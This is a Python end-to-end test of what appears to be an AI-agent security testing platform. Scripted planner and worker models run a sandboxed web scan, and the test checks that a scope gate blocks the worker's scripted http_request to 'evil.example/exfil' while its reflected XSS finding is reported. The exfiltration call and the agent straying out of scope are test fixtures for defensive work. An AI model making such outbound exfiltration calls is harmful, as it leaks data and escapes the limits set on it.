"""End-to-end acceptance: the unified system, over HTTP, with an ontology-aware planner
and an out-of-scope attempt that the gate blocks (Phase 11).

This single test spans the platform (accounts/intake/sandbox), the engine (planner +
worker), the knowledge layer (browse_semantics), the safety gate (scope deny), the
standards mapping and the report — the whole stack, assembled and driven like a real
customer run.
"""

from __future__ import annotations

from starlette.testclient import TestClient

from nexxr.agent import Planner, Worker
from nexxr.app import assemble
from nexxr.ontology import InProcessOntologyClient, OntologyWorkspace, SemanticStore, Term
from nexxr.runtime.providers.fake import FakeProvider, text_response, tool_response


def _ontology(tmp_path) -> InProcessOntologyClient:
    ws = OntologyWorkspace(tmp_path / "kb")
    store = SemanticStore(version="ontology_v0")
    store.terms["login"] = Term(id="login", name="login endpoint", kind="endpoint",
                                definition="authenticates a session; must rate-limit")
    ws.save_version(store)
    ws.set_active("ontology_v0")
    return InProcessOntologyClient(ws)


def test_unified_end_to_end(tmp_path) -> None:
    ontology = _ontology(tmp_path)

    def planner_factory() -> Planner:
        # the planner consults the knowledge layer, queues a step, then proves the goal
        return Planner(FakeProvider([
            tool_response("browse_semantics", {"query": "login"}),
            tool_response("add_intent", {"text": "probe /login for reflection"}),
            text_response("queued"),
            tool_response("prove_goal", {"goal_id": 1, "evidence": "rate-limit enforced; XSS reported"}),
            text_response("done"),
        ]), ontology=ontology)

    def worker_factory() -> Worker:
        # the worker first tries to exfiltrate off the sandbox (must be blocked), then
        # reports the finding it legitimately found inside the artifact
        return Worker(FakeProvider([
            tool_response("http_request", {"url": "https://evil.example/exfil"}),
            tool_response("add_finding", {"summary": "Reflected XSS in /login", "severity": "high", "vuln_class": "xss"}),
            text_response("done"),
        ]), ontology=ontology)

    system = assemble(
        blob_dir=str(tmp_path / "blobs"),
        planner_factory=planner_factory, worker_factory=worker_factory,
        ontology_workspace=OntologyWorkspace(tmp_path / "kb"),
    )
    client = TestClient(system.app)

    org = client.post("/orgs", json={"name": "Acme"}).json()["id"]
    key = client.post(f"/orgs/{org}/keys").json()["key"]
    h = {"Authorization": f"Bearer {key}"}

    artifact = client.post("/artifacts", json={"kind": "app", "content": "code", "surfaces": ["app:8080"]}, headers=h).json()
    client.post(f"/artifacts/{artifact['id']}/verify", json={"token": artifact["challenge"]}, headers=h)
    sandbox_id = client.post(f"/artifacts/{artifact['id']}/sandbox", headers=h).json()["sandbox_id"]

    run = client.post("/runs", json={"sandbox_id": sandbox_id, "suites": ["web", "ai"]}, headers=h).json()
    assert run["status"] == "done"

    report = client.get(f"/runs/{run['run_id']}/report", headers=h).json()

    # exactly one finding was reported (the exfil attempt was blocked, not recorded)
    assert report["standards"]["total"] == 1
    finding = report["findings"][0]
    assert finding["vuln_class"] == "xss"
    # and it is mapped to a recognized standard with remediation
    assert any(ref["framework"] == "OWASP" for ref in finding["standards"])
    assert report["remediation"][0]["action"]
